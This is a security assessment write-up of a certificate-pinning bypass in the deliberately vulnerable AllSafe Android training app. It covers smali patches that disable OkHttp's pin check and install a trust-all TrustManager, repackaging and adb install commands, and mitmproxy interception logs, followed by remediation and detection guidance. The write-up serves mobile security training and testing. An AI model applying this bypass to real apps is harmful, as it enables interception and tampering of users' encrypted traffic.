# AllSafe — Certificate Pinning Bypass (Challenge 10)

**Security Assessment Report**

| | |
|---|---|
| **App** | AllSafe (`infosecadventures.allsafe`) v1.5 (versionCode 5) |
| **Week** | 06 — Vulnerable WebView & Certificate Pinning Bypass |
| **Challenge** | 10 — Certificate Pinning Bypass `[HARD]` — "Intercept traffic and bypass certificates" |
| **Category** | Network Security / Client-Side Certificate Pinning & Tamper Resistance |
| **Component** | `infosecadventures.allsafe.challenges.CertificatePinning`; OkHttp 4.9.0 `CertificatePinner`, `Platform.platformTrustManager`, `BasicCertificateChainCleaner` |
| **MASVS** | MASVS-NETWORK-2 (Identity pinning); MASVS-RESILIENCE-2 (Anti-tampering — defense-in-depth gap) |
| **MASTG** | MASTG-TEST-0244 (Missing Certificate Pinning in Network Traffic), MASTG-TECH-0012 (Bypassing Certificate Pinning), MASTG-KNOW-0015 (Certificate Pinning) |
| **Severity** | **High** — CVSS 3.1: **7.7** `CVSS:3.1/AV:L/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` for the demonstrated local repackaging vector; network-MITM variant **7.4** `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N` once the client trust boundary is defeated |
| **CWE** | CWE-295 (Improper Certificate Validation), CWE-693 (Protection Mechanism Failure) |
| **Android / device** | Waydroid 1.6.3, Android 13 (API 33), LineageOS-based `lineage_waydroid_x86_64` `userdebug` image, x86_64. Target package installed with `DEBUGGABLE` flag; ADB shell uid 2000; no `su`/root required for the APK-patching path. |
| **Tool versions** | apktool 2.7.0-dirty, smali 2.5.2, jadx 1.5.7, mitmproxy 12.3.1, apksigner 0.9 (Android build-tools 34.0.0), Python 3.14.10, Waydroid 1.6.3. Frida CLI 17.27.6 was available but was not needed for the final APK-patch path. |

---

## 1. Summary

AllSafe implements the Challenge 10 certificate-pinning feature entirely inside the Android client using OkHttp's `CertificatePinner`. The implementation is not anchored to a preconfigured, trusted pin set. Instead, it first makes an "extract" request with an intentionally invalid pin (`sha256/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=`), parses the real `sha256/...` fingerprints out of OkHttp's `SSLPeerUnverifiedException` message in the failure callback, and then builds a second pinner from those harvested values for the actual `[SEND REQUEST]` action.

That design is client-side only and trust-on-first-use (TOFU). The APK is also marked `android:debuggable="true"`, is signed with a debug key, and contains no application integrity, signature, or attestation checks in the `infosecadventures.allsafe` code. There is no static pin set in `network_security_config.xml`, and no `debug-overrides` or user-CA trust anchor.

In the lab, the APK was decoded, patched at the smali/OkHttp layer, re-signed, and reinstalled on the Waydroid device. The patch made OkHttp's pin check a no-op, replaced the platform default trust manager with a trust-all manager, made certificate-chain cleaning an identity operation, and preconfigured an explicit HTTP proxy. mitmproxy then intercepted both `GET https://httpbin.io/json` requests from the app, decrypted the 200 OK JSON response, and the app displayed **"Successful connection over HTTPS!"**. The interception is evidenced by matching proxy/logcat/screenshot timestamps (`08:15:40 UTC`).

This is a real weakness in the app's security architecture: certificate pinning is relied on as a client-side control but can be removed by anyone able to repackage or instrument the APK (no root or Frida server was required here — only `adb install` of a re-signed APK). In a production app, the same gaps allow a modified-client attacker or a device with a trusted interception CA to read and modify all pinned HTTPS traffic.

---

## 2. Background

**Certificate pinning** narrows an app's trust from "any CA in the platform trust store" to a specific certificate or public key (usually the Subject Public Key Info, or SPKI) for a host. On Android this is commonly implemented with:

- **Network Security Configuration (NSC)** (`<pin-set>` in `res/xml/network_security_config.xml`), interpreted by platform networking components; or
- **Application/library code**, such as OkHttp's `CertificatePinner`, which checks the peer certificate chain against configured SHA-256 SPKI pins after the TLS handshake.

Pinning is a **client-side defense-in-depth** control. The server does not know whether the client actually checked a pin, and the client binary runs on a device controlled by the user/attacker. If an app has no tamper resistance and no server-side attestation, an attacker can:

1. Decompile and modify the APK to disable the pin check (or force a trust-all `TrustManager`), then re-sign and reinstall it; or
2. Use runtime instrumentation such as Frida/Xposed/objection to hook `CertificatePinner.check(...)`, `TrustManager` calls, or hostname verification.

A related design flaw is **trust-on-first-use pinning** or deriving pins from the first connection. If the first connection is not already pinned to a trusted value, whoever supplies the certificate chain on that first connection becomes the effective pin set. Parsing pins out of a failure message is especially fragile: the exception text is diagnostic, not a security boundary, and the app is effectively learning its trust anchors from the untrusted connection it is supposed to be protecting.

---

## 3. Recon

### 3.1 Target metadata

From the installed package and the decoded manifest/apktool metadata:

```text
package:            infosecadventures.allsafe
versionName:        1.5
versionCode:        5
minSdkVersion:      23
targetSdkVersion:   35
application flags:  DEBUGGABLE HAS_CODE ALLOW_CLEAR_USER_DATA ALLOW_BACKUP
```

Relevant `AndroidManifest.xml` entries:

```xml
<uses-permission android:name="android.permission.INTERNET"/>
<uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
...
<application
    android:debuggable="true"
    android:networkSecurityConfig="@xml/network_security_config"
    ...>
```

The application class is `infosecadventures.allsafe.ArbitraryCodeExecution` (a challenge hook used elsewhere in the training app), and the app requests external-storage/audio permissions for other challenges; neither is used by the Certificate Pinning flow.

### 3.2 Network security configuration

`res/xml/network_security_config.xml` in the original APK:

```xml
<?xml version="1.0" encoding="utf-8"?>
<network-security-config>
    <domain-config cleartextTrafficPermitted="true">
        <domain includeSubdomains="true">infosecadventures.io</domain>
    </domain-config>
</network-security-config>
```

Observations:

- No `<pin-set>`; no static certificate pinning is configured through NSC.
- No `<debug-overrides>` or user-added CA trust anchors. Because the app targets API 35, user-installed CAs are not trusted by default, which is why the lab patch must also bypass/replace the platform trust manager, not only OkHttp's pinner.
- Cleartext is allowed only for `infosecadventures.io`; the challenge endpoint `httpbin.io` is HTTPS-only.

### 3.3 Challenge UI and code path

The challenge screen is:

- Title: **Certificate Pinning**
- Badge: `[CHALLENGE 10]`, `[HARD]`
- Heading: **BYPASS THE PINNING**
- Mission briefing: *"In this challenge, your task is to intercept the traffic and bypass the certificate pinning. The implementation is fairly good, so you might have to use Frida or patch the APK."*
- Action button: `[SEND REQUEST]`

Relevant class: `infosecadventures.allsafe.challenges.CertificatePinning` (Kotlin-origin fragment decompiled to Java, smali in `smali_classes4`; OkHttp dependency classes in `smali_classes7`).

Behavior:

1. `onCreateView()` calls `extractPeerCertificateChain()` immediately.
2. `extractPeerCertificateChain()` builds an `OkHttpClient` whose `CertificatePinner` contains **only** the invalid placeholder pin:
   `sha256/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=`.
3. It sends `GET https://httpbin.io/json` with that pinner.
4. On failure, the callback (`CertificatePinning$2.onFailure`) logs the full exception message to logcat under `ALLSAFE` and displays it in a snackbar via `SnackUtil`, then parses `e.getMessage()`, splits it into lines, and for every line beginning with `sha256` (other than the invalid placeholder) stores the fingerprint in `hashes` (stripping anything after `:` via `split(":")[0]`).
5. When the user taps `[SEND REQUEST]`, `lambda$onCreateView$0()` builds a new `CertificatePinner` using all harvested hashes for `httpbin.io`, sends `GET https://httpbin.io/json` again, and on success logs the full response body under log tag `ALLSAFE` and shows the snackbar **"Successful connection over HTTPS!"**.

### 3.4 Integrity / anti-tampering controls

The decompiled `infosecadventures.allsafe` code and manifest contain no `PlayIntegrity`, `SafetyNet`, signature verification (`GET_SIGNATURES` / `checkSignature` / `hasSigningCertificate`), or APK integrity checks. The original APK is debug-key signed (`CN=Android Debug`, certificate SHA-256 `b1c87b48...`), allowing a trivial repackage-and-reinstall path once the original package is uninstalled.

---

## 4. Static Analysis

### 4.1 Decompilation

```bash
apktool d -f -o decoded /home/redkite/Androidpen/allsafe/allsafe.apk
jadx -d /tmp/opencode/allsafe-jadx /home/redkite/Androidpen/allsafe/allsafe.apk
```

Relevant artifacts from the original decode:

- `smali_classes4/infosecadventures/allsafe/challenges/CertificatePinning.smali`
- `smali_classes7/okhttp3/CertificatePinner.smali`
- `smali_classes7/okhttp3/internal/platform/Platform.smali`
- `smali_classes7/okhttp3/internal/tls/BasicCertificateChainCleaner.smali`
- `smali_classes7/okhttp3/OkHttpClient$Builder.smali`
- `res/xml/network_security_config.xml`

The full decompiled class and manifest excerpts are preserved in [`evidence/7.static_analysis_evidence.txt`](evidence/7.static_analysis_evidence.txt).

### 4.2 Vulnerable implementation

Key decompiled code from `CertificatePinning.java`:

```java
private static final String INVALID_HASH =
        "sha256/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=";

private final List<String> hashes = new ArrayList();

private void extractPeerCertificateChain() {
    OkHttpClient okHttpClient = new OkHttpClient.Builder()
        .certificatePinner(
            new CertificatePinner.Builder()
                .add("httpbin.io", INVALID_HASH)
                .build())
        .build();
    Request request = new Request.Builder()
        .url("https://httpbin.io/json").build();
    okHttpClient.newCall(request).enqueue(new AnonymousClass2());
}

/* CertificatePinning$2.onFailure */
public void onFailure(Call call, final IOException e) {
    // ... post to UI thread ...
    String message = e.getMessage();
    if (message != null) {
        CertificatePinning.this.hashes.clear();
        String[] lines = message.split(System.getProperty("line.separator"));
        for (String line : lines) {
            if (!line.trim().equals(CertificatePinning.INVALID_HASH)
                    && line.trim().startsWith("sha256")) {
                String pin = line.trim().split(":")[0].trim();
                CertificatePinning.this.hashes.add(pin);
            }
        }
    }
}

/* lambda$onCreateView$0 - on [SEND REQUEST] */
CertificatePinner.Builder certificatePinner = new CertificatePinner.Builder();
for (String hash : this.hashes) {
    Log.d("ALLSAFE", hash);
    certificatePinner.add("httpbin.io", hash);
}
OkHttpClient okHttpClient = new OkHttpClient.Builder()
    .certificatePinner(certificatePinner.build())
    .build();
Request request = new Request.Builder()
    .url("https://httpbin.io/json").build();
okHttpClient.newCall(request).enqueue(new AnonymousClass1());
```

On response (`CertificatePinning$1.onResponse`) the app executes:

```java
Log.d("ALLSAFE", ((ResponseBody) Objects.requireNonNull(response.body())).string());
// ...
if (response.isSuccessful()) {
    SnackUtil.INSTANCE.simpleMessage(activity, "Successful connection over HTTPS!");
}
```

### 4.3 Why it is vulnerable

| Weakness | Detail |
|---|---|
| Pins are not configured statically | No real pin exists in the APK or NSC. The only hardcoded pin is a deliberately invalid placeholder. |
| Pins are harvested from an exception message | `onFailure` parses `IOException.getMessage()` (OkHttp's `SSLPeerUnverifiedException` text) for `sha256` lines. Diagnostic text is not a trust anchor and can be influenced by the certificate chain actually presented on the first connection. |
| Trust-on-first-use bootstrap | If the first request completes against an interception CA (because the client trusts it, is debug/repackaged, or the device trust store is modified), the app pins the attacker's chain for subsequent requests. |
| Pinning is purely client-side and bypassable | OkHttp's enforcement point (`CertificatePinner.check$okhttp`) is ordinary app code and can be patched out with a 3-instruction smali edit. |
| No anti-tampering / integrity checks | `android:debuggable="true"`, debug signing key, no signature verification, no Play Integrity/SafetyNet/attestation check, no obfuscation of OkHttp internals. The APK can be re-signed and reinstalled with `adb install`. |
| User CA not trusted by default — but trust manager is modifiable | `targetSdk=35` with no `debug-overrides` blocks a plain mitmproxy CA by default, but replacing `Platform.platformTrustManager()` with a trust-all manager defeats that boundary in the same patch. |
| Pin material is logged and surfaced | Harvested hashes are written to logcat with `Log.d("ALLSAFE", hash)` and failures are shown via `SnackUtil` with `e.getMessage()`, leaking internal diagnostics that help a tester identify the pinner and bypass it. |

### 4.4 OkHttp enforcement internals

The patched APK targets OkHttp 4.9.0 (observed `User-Agent: okhttp/4.9.0`). The relevant call chain is:

- `RealConnection` calls `CertificatePinner.check$okhttp(hostname, cleanedPeerCertificatesFn)` after the TLS handshake.
- `OkHttpClient` default construction obtains a trust manager via `Platform.platformTrustManager()` and an SSL socket factory via `Platform.newSslSocketFactory(...)`.
- Chain cleaning for pin checks uses `BasicCertificateChainCleaner.clean(chain, hostname)` (or an Android-specific cleaner if the trust manager supports it).

The original smali for `CertificatePinner.check$okhttp` is a normal Kotlin-compiled method that calls `findMatchingPins`, invokes the cleaned-certificate callback, and throws `SSLPeerUnverifiedException` on mismatch. Replacing it with `return-void` removes pin enforcement without touching app resources.

---

## 5. Dynamic Analysis

### 5.1 Environment and topology

- Device: Waydroid container `192.168.240.112`, Android 13/API 33, x86_64.
- Host bridge reachable from the container: `192.168.240.1`.
- Interception proxy: mitmproxy 12.3.1 listening on host `0.0.0.0:8080`, addon [`artifacts/mitm_addon.py`](artifacts/mitm_addon.py), raw flow file `mitm_flows.mitm`, text log `mitm_flows.log`.
- ADB: `adb devices` authorized; shell uid 2000 (`shell`), `ro.debuggable=0`, no `su` binary and no `frida-server` present. The lab used ADB for install/input/logcat plus APK repackaging, not root or Frida.
- App under test: patched AllSafe APK installed after uninstalling the original (different signing key):

```text
original APK SHA-256:  d6792d6634a033f048f935f1269179d3c27b859c4c34b1e9e5b008a88375efd9
patched APK SHA-256:   514bceabe063dfe57e6734e1221187af69829ef002b07000530627b7bb04bbff
original signer cert:  b1c87b4883a79ff61f28061df84d2b5cbffe13705a3b59679c3e942cbaadb8ae
patched signer cert:   c73f0f2d70e3885233ae0ef4a3c42627ef9e82dc3e4ef77b2e361553ce1b9ecb
patched signature:     v1=true, v2=true, v3=true (apksigner verified)
```

### 5.2 Applied patch (smali/OkHttp layer)

The full patch diff is in [`evidence/8.smali_patch_diff.txt`](evidence/8.smali_patch_diff.txt). It changes five locations in `smali_classes7`:

| Target | Modification | Effect |
|---|---|---|
| `okhttp3.CertificatePinner.check$okhttp(String, Function0)` | Replace body with `.locals 0` + `return-void` | OkHttp never enforces pins, even when the invalid placeholder or harvested pins are configured. |
| `okhttp3.internal.platform.Platform.platformTrustManager()` | Return new `okhttp3.internal.platform.TrustAllTrustManager` | Default OkHttp SSL context accepts mitmproxy's CA-signed certificate for `httpbin.io`. |
| New `okhttp3.internal.platform.TrustAllTrustManager` | Implements `X509TrustManager`; `checkClientTrusted`/`checkServerTrusted` are no-ops, `getAcceptedIssuers()` returns an empty array | Trust-all trust manager. |
| `okhttp3.internal.tls.BasicCertificateChainCleaner.clean(List, String)` | Return `p1` unchanged | Avoids chain-path validation failing against the empty accepted-issuer set. |
| `okhttp3.OkHttpClient$Builder.<init>()` | After constructor init, set `proxy = new Proxy(HTTP, InetSocketAddress.createUnresolved("192.168.240.1", 8080))` | Explicit deterministic routing through the host mitmproxy, independent of Android global proxy settings. |

Minimal example of the pinner patch:

```smali
.method public final check$okhttp(Ljava/lang/String;Lkotlin/jvm/functions/Function0;)V
    .locals 0
    .param p1, "hostname"    # Ljava/lang/String;
    .param p2, "cleanedPeerCertificatesFn"    # Lkotlin/jvm/functions/Function0;

    return-void
.end method
```

Build flow (implemented in [`artifacts/patch_apk.sh`](artifacts/patch_apk.sh) and [`artifacts/patch_smali.py`](artifacts/patch_smali.py)):

1. `apktool d` the original APK.
2. Apply smali edits to the decoded tree.
3. Assemble dex with `smali assemble -a 33` for `smali_classes4` (reassembled unchanged) and `smali_classes7` (contains all functional changes).
4. Repackage the APK from the original zip, removing old JAR signature files and replacing `classes4.dex` and `classes7.dex` (resources stay untouched).
5. `zipalign -f -p 4` and `apksigner sign` with the Android debug keystore.
6. Install via `adb install` after `adb uninstall` because original and patched signing certificates differ.

### 5.3 Interception trace

**Initial request on opening the Certificate Pinning fragment** (`extractPeerCertificateChain()`):

- Flow timestamp: `2026-12-20T08:14:26.973959+00:00`
- TLS SNI: `httpbin.io`
- Client: `192.168.240.112:51922`
- Request line as logged: `GET https://httpbin.io/json` (the addon prints `https://httpbin.io443/json` due to host+port formatting; actual Host header is `httpbin.io`)
- User-Agent: `okhttp/4.9.0`
- Response: `200 OK`, `Content-Length: 421`, `Content-Type: application/json; charset=utf-8`
- App-side result: no `ALLSAFE` failure log and no crash; the invalid-pin check was bypassed and the response completed.

**Final `[SEND REQUEST]` click** (the evidence screenshot run):

- Flow timestamp: `2026-12-20T08:15:40.380734+00:00`
- Client: `192.168.240.112:42472`
- Request: `GET https://httpbin.io/json`, `Host: httpbin.io`, `User-Agent: okhttp/4.9.0`
- TLS SNI: `httpbin.io`
- Response: `200 OK`, `Server: ...` (upstream response), 421-byte JSON slideshow body decrypted by mitmproxy.
- App logcat (`08:15:40.618`, tag `ALLSAFE`): full pretty-printed JSON response, including `"title": "Sample Slide Show"`.
- UI screenshot (taken immediately after the `ALLSAFE` log appeared): challenge screen with bottom snackbar **"Successful connection over HTTPS!"** and `OK` action.

Matching flow text (excerpt; full evidence in [`evidence/5.mitmproxy_success_flow_081540.log`](evidence/5.mitmproxy_success_flow_081540.log)):

```text
[TLS] SNI=httpbin.io

===== 2026-12-20T08:15:40.380734+00:00 INTERCEPTED REQUEST =====
GET https://httpbin.io443/json
Client: ('192.168.240.112', 42472)
HTTP/HTTP/1.1
Host: httpbin.io
Connection: Keep-Alive
Accept-Encoding: gzip
User-Agent: okhttp/4.9.0
===== INTERCEPTED RESPONSE =====
Status: 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 421

{
  "slideshow": {
    "author": "Yours Truly",
    ...
    "title": "Sample Slide Show"
  }
}
```

Note on the full flow log ([`evidence/3.mitmproxy_intercepted_flows.log`](evidence/3.mitmproxy_intercepted_flows.log)): it contains five `GET https://httpbin.io/json` requests. The first (`08:14:26`) was the fragment-creation extraction request; three later clicks (`08:14:59`, `08:15:24`, `08:15:40`) returned intercepted `200 OK` responses. One click at `08:15:09` received a `502 Bad Gateway` HTML body (`server closed connection`, preserved in [`evidence/4b.allsafe_logcat_502_retry.txt`](evidence/4b.allsafe_logcat_502_retry.txt)); the proxy addon logged the request/TLS SNI but no response block for that attempt, and the app correctly did not show the success snackbar because `response.isSuccessful()` was false. The final `08:15:40` `200 OK` flow is the one correlated with the screenshot and logcat in this report.

### 5.4 Evidence

| Evidence | File |
|---|---|
| Challenge brief screen | [`evidence/1.challenge_brief.png`](evidence/1.challenge_brief.png) |
| Success snackbar after intercepted request | [`evidence/2.successful_connection_snackbar.png`](evidence/2.successful_connection_snackbar.png) |
| mitmproxy intercepted flows (text, all attempts) | [`evidence/3.mitmproxy_intercepted_flows.log`](evidence/3.mitmproxy_intercepted_flows.log) |
| mitmproxy raw flow capture | [`evidence/3.mitmproxy_intercepted_flows.mitm`](evidence/3.mitmproxy_intercepted_flows.mitm) |
| App logcat showing decrypted JSON response | [`evidence/4.allsafe_logcat_https_response.txt`](evidence/4.allsafe_logcat_https_response.txt) |
| App logcat for non-2xx retry (502, no snackbar) | [`evidence/4b.allsafe_logcat_502_retry.txt`](evidence/4b.allsafe_logcat_502_retry.txt) |
| Isolated matching `08:15:40` intercepted flow | [`evidence/5.mitmproxy_success_flow_081540.log`](evidence/5.mitmproxy_success_flow_081540.log) |
| Device / package / APK signing verification | [`evidence/6.device_package_and_apk_verification.txt`](evidence/6.device_package_and_apk_verification.txt) |
| Static analysis excerpts | [`evidence/7.static_analysis_evidence.txt`](evidence/7.static_analysis_evidence.txt) |
| Smali patch diff | [`evidence/8.smali_patch_diff.txt`](evidence/8.smali_patch_diff.txt) |
| Evidence index and hashes | [`evidence/9.evidence_index.md`](evidence/9.evidence_index.md) |

---

## 6. Exploitation

### 6.1 Prerequisites

- Original APK at `/home/redkite/Androidpen/allsafe/allsafe.apk` (SHA-256 `d6792d...`).
- Android/Waydroid device with ADB authorization and ability to uninstall/install APKs.
- Host reachable from the device at `192.168.240.1:8080` (Waydroid host bridge).
- Tools: `apktool`, `smali`, `apksigner`/`zipalign`, `mitmdump`, `adb`, Python 3 with `dbus`/`gi`/Pillow for portal screenshots.

### 6.2 Reproducible steps

1. **Build the patched, re-signed APK**

   ```bash
   cd /home/redkite/Projects/Android_pwned/allsafe/weeks/week-06-webview-certificate-pinning/certificate-pinning-bypass/artifacts
   PROXY_HOST=192.168.240.1 PROXY_PORT=8080 \
     ./patch_apk.sh \
     /home/redkite/Androidpen/allsafe/allsafe.apk \
     ./allsafe-patched-certpin-bypass.apk
   ```

   Result: `allsafe-patched-certpin-bypass.apk`, SHA-256 `514bceabe063dfe57e6734e1221187af69829ef002b07000530627b7bb04bbff`, verified v1/v2/v3.

2. **Start the interception proxy**

   ```bash
   mkdir -p /tmp/opencode/certpin-lab
   MITM_FLOW_LOG=/tmp/opencode/certpin-lab/mitm_flows.log \
     mitmdump --listen-host 0.0.0.0 --listen-port 8080 \
       -s ./mitm_addon.py -w /tmp/opencode/certpin-lab/mitm_flows.mitm
   ```

   The addon logs TLS SNI, request/response headers, status and bodies to `$MITM_FLOW_LOG`.

3. **Install the patched APK**

   ```bash
   adb uninstall infosecadventures.allsafe 2>/dev/null || true
   adb install ./allsafe-patched-certpin-bypass.apk
   ```

4. **Launch AllSafe and open Challenge 10**

   ```bash
   adb shell am start -n infosecadventures.allsafe/.MainActivity
   sleep 4
   adb shell input tap 40 68        # hamburger / navigation drawer
   sleep 1
   adb shell input tap 150 828      # "Certificate Pinning" drawer item
   ```

   Opening the fragment triggers the initial `extractPeerCertificateChain()` request. The first mitmproxy flow (`GET https://httpbin.io/json` → `200 OK`) proves the invalid-pin extraction request was bypassed.

5. **Trigger `[SEND REQUEST]` and capture the response**

   ```bash
   adb logcat -c
   adb shell input tap 960 523      # [SEND REQUEST]
   # Wait for the app to log the response body (or retry if httpbin.io returns 5xx)
   adb logcat -d -s ALLSAFE
   ```

   In the successful run, the `ALLSAFE` logcat body appeared at `08:15:40.618` and the mitmproxy log recorded `200 OK` at `08:15:40.380734`.

6. **Capture the UI evidence**

   ```bash
   python3 ../artifacts/screenshot_portal.py /tmp/success.png --crop-top 29
   ```

   Wait to capture until the `Successful connection over HTTPS!` snackbar is visible (the script used for this lab polled `adb logcat -d -s ALLSAFE` for the response body, waited briefly, then captured).

### 6.3 Proof of Concept artifacts

- Builder and patch code: [`artifacts/patch_apk.sh`](artifacts/patch_apk.sh), [`artifacts/patch_smali.py`](artifacts/patch_smali.py)
- Interception addon: [`artifacts/mitm_addon.py`](artifacts/mitm_addon.py)
- Screenshot helper: [`artifacts/screenshot_portal.py`](artifacts/screenshot_portal.py)
- Patched APK: [`artifacts/allsafe-patched-certpin-bypass.apk`](artifacts/allsafe-patched-certpin-bypass.apk)
- Evidence directory: [`evidence/`](evidence/)

The observed challenge success screen is below:

![Challenge 10 success snackbar after intercepted HTTPS request](evidence/2.successful_connection_snackbar.png)

---

## 7. Impact

**Confidentiality (High):** With the pinning and trust checks neutralized, every HTTPS request/response made through OkHttp is available in plaintext to the interception proxy. For this challenge that is the `GET https://httpbin.io/json` response; in a production app with the same flaw it would expose session tokens, API responses, PII, or credentials that the app believed were protected against MITM.

**Integrity (High):** The same position allows modification of requests and responses: an attacker who can intercept the client can alter JSON payloads, inject fields, or replay responses because the app no longer verifies the server's pinned identity. In the demonstrated lab run, the app accepted a certificate issued by the mitmproxy CA and displayed data supplied through the proxy.

**Availability (Low/None):** No availability impact demonstrated by this specific bypass.

**Threat model and prerequisites:** The demonstrated exploit requires the ability to install a re-signed APK on the device (here `adb install` after uninstall). That is realistic for:

- A user or attacker with physical/USB/ADB access to a device, or a compromised device;
- A malicious actor distributing a repackaged APK through a third-party store;
- Any environment where an attacker can place a trusted interception CA (MDM/enterprise proxy, user-installed CA on a debuggable/older configuration, or a device with a modified trust store) and the client is not tamper-protected.

The weakness does **not** let a remote network attacker break an unmodified, properly pinned release build purely by sitting on the network. It is nevertheless a real security control failure because the app relies on client-side pinning while shipping a debuggable, re-signable, uninstrumented APK with no server-side attestation and with pin values derived from runtime exception text. A production threat model that relies on pinning to stop MITM must treat repackaging/instrumentation resistance and server-side integrity as part of the control; those are absent here.

**Severity rationale:** The local repackaging vector scores 7.7 (High) because the attacker can install a modified client and then read/write the victim app's HTTPS traffic with no special privileges beyond local install access. The equivalent network-MITM scenario (with a trusted interception certificate or compromised CA position) scores 7.4 (High).

---

## 8. Remediation

### 8.1 Primary fixes

1. **Replace the dynamic invalid-pin/exception-parsing design with static, preconfigured pins.**
   - Do not send an initial request with a fake pin and do not parse pins out of `SSLPeerUnverifiedException.getMessage()`.
   - Do not store pin values in logcat or display exception internals to the user.
   - Configure pins at build time or via a securely signed, authenticated update channel — never from the first network response.

2. **Use Network Security Configuration with a `<pin-set>` and backup pins** for platform-honored connections, and configure OkHttp's `CertificatePinner` explicitly with the same static pins where OkHttp does not consume NSC pinning. Example NSC configuration:

   ```xml
   <?xml version="1.0" encoding="utf-8"?>
   <network-security-config>
       <base-config cleartextTrafficPermitted="false">
           <trust-anchors>
               <certificates src="system" />
           </trust-anchors>
       </base-config>
       <domain-config cleartextTrafficPermitted="false">
           <domain includeSubdomains="false">httpbin.io</domain>
           <pin-set expiration="2027-12-31">
               <!-- Base64(SHA-256(SubjectPublicKeyInfo)) of the leaf key -->
               <pin digest="SHA-256">LEAF_SPKI_SHA256_BASE64</pin>
               <!-- Backup pin for rotation / intermediate key -->
               <pin digest="SHA-256">BACKUP_SPKI_SHA256_BASE64</pin>
           </pin-set>
       </domain-config>
   </network-security-config>
   ```

   OkHttp static pinner form (if the HTTP stack is OkHttp):

   ```java
   OkHttpClient client = new OkHttpClient.Builder()
       .certificatePinner(new CertificatePinner.Builder()
           .add("httpbin.io", "sha256/LEAF_SPKI_SHA256_BASE64")
           .add("httpbin.io", "sha256/BACKUP_SPKI_SHA256_BASE64")
           .build())
       .build();
   ```

   Pin a leaf key plus at least one backup key/intermediate to support rotation; include an expiry/rotation procedure and test failover before deployment. **Do not** use `INVALID_HASH` as a probe or catch-and-learn pattern in production.

3. **Fix the failure behavior.**
   - On pin mismatch, fail closed with a generic user message and log only sanitized diagnostics server-side/client telemetry; never put the full certificate chain exception into UI/logcat.
   - Do not expose pin hashes via `Log.d("ALLSAFE", hash)` or snackbar messages.
   - Ensure the request path never falls back to an unpinned client after an error.

### 8.2 Release hardening / defense in depth

- Set `android:debuggable="false"` for release builds and publish only release-signed APKs; remove test/debug signing keys from the distribution path.
- Do not ship `debug-overrides` user-CA trust in production configuration; if a QA build needs it, gate it to a non-production build variant and sign/verify that variant separately.
- Implement app integrity/anti-tampering checks (signature verification, Play Integrity API or equivalent attestation, root/hook/Frida detection) with **server-side verification** for sensitive flows. Client-side checks alone can be patched, so treat them as defense-in-depth, not the primary control.
- Consider splitting sensitive logic/traffic behind server-side device/session attestation, short-lived tokens, and rate limits so a repackaged client cannot simply present stolen or replayed responses.
- Apply R8/ProGuard obfuscation and avoid exposing third-party pinning internals in a trivially hookable form; add certificate pinning failure telemetry and alerting.

### 8.3 Verification of the fix

1. Build a release APK and confirm `apksigner verify --verbose --print-certs` shows the expected release certificate and `dumpsys package ...` no longer reports `DEBUGGABLE`.
2. Static checks: confirm no `sha256/AAAA...` placeholder, no `getMessage()` pin harvesting, no `Log.d` of pin values, and a static `<pin-set>`/`CertificatePinner` with valid pin(s) and backup pin(s).
3. Dynamic MITM test: trust a test proxy CA in a debug variant, run mitmproxy for `httpbin.io`, and verify the request **fails with a pinning/trust error** and no response body is logged. Repeat after disabling proxy CA and verify the legitimately pinned endpoint succeeds.
4. Test pin rotation: rotate to the backup key and confirm the app continues to connect while the old pin is retired; verify expired pin handling fails safely.
5. Attempt a re-signed repackage in a test environment and confirm integrity checks/server attestation reject it (or document the residual risk if resilience controls are out of scope).

---

## 9. Detection / Testing Notes

**Static review**

- Decompile/inspect the manifest for `android:debuggable="true"`, `android:networkSecurityConfig`, `android:allowBackup`, debug signing, and absence of signature/attestation APIs. Tools: `apktool`, `jadx`, `apkanalyzer`, MobSF, custom CI/Semgrep rules.
- Search for OkHttp `CertificatePinner`, `sha256/` literals, `CertificatePinner$Builder`, `platformTrustManager`, `BasicCertificateChainCleaner`, and any code that reads `SSLPeerUnverifiedException`, `getMessage()`, `split("sha256")`, or parses pin text. Note that an invalid placeholder pin (`sha256/AAAA...`) is a strong smell for the Trust-On-First-Use/exception-harvesting anti-pattern.
- Inspect NSC for `<pin-set>` / `<debug-overrides>` / `<trust-anchors>`; remember that OkHttp and some third-party stacks may not automatically honor NSC pin sets, so verify the actual stack's configuration too.

**Dynamic review**

- Install a user/test CA where allowed and run mitmproxy/Burp; then repeat with instrumentation (Frida/objection, e.g., hooking `okhttp3.CertificatePinner.check` / `check$okhttp`, `X509TrustManager`, `SSLContext`, or `OkHttpClient` builders) and with a repackaged debug build. Compare whether decrypted traffic is observable and whether the app shows a success path.
- Test that a pin mismatch fails closed and does not reveal pin values in logcat/UI; test with an intercepted CA certificate signed by a non-pinned CA.
- Use `logcat` filtering around network actions to catch leaked pin/response data (`ALLSAFE` in this lab), and correlate proxy flow timestamps with app logs for evidence.

**Detection opportunities**

- Monitor TLS/pinning failure telemetry; a spike in pin mismatch failures on real devices can indicate interception, proxy inspection, or pin rotation errors.
- Enforce server-side attestation (Play Integrity verdict, app signing certificate binding, device integrity) on sensitive endpoints; alert on requests from debug-signed or unknown app signatures.
- In CI, fail builds that set `android:debuggable="true"` in release, ship debug keys, contain placeholder `sha256/AAAA...` pins, or lack a configured pin set for first-party endpoints.

---

## 10. References

- OWASP MASVS-NETWORK-2 — Identity pinning: <https://mas.owasp.org/MASVS/controls/MASVS-NETWORK-2/>
- OWASP MASVS-RESILIENCE-2 — Anti-tampering mechanisms: <https://mas.owasp.org/MASVS/controls/MASVS-RESILIENCE-2/>
- OWASP MASTG-TEST-0244 — Missing Certificate Pinning in Network Traffic: <https://mas.owasp.org/MASTG/tests/android/MASVS-NETWORK/MASTG-TEST-0244/>
- OWASP MASTG-TEST-0242 — Missing Certificate Pinning in Network Security Configuration: <https://mas.owasp.org/MASTG/tests/android/MASVS-NETWORK/MASTG-TEST-0242/>
- OWASP MASTG-TECH-0012 — Bypassing Certificate Pinning: <https://mas.owasp.org/MASTG/techniques/android/MASTG-TECH-0012>
- OWASP MASTG-KNOW-0015 — Certificate Pinning: <https://mas.owasp.org/MASTG-KNOW-0015>
- OWASP Cheat Sheet Series — Pinning Cheat Sheet: <https://cheatsheetseries.owasp.org/cheatsheets/Pinning_Cheat_Sheet.html>
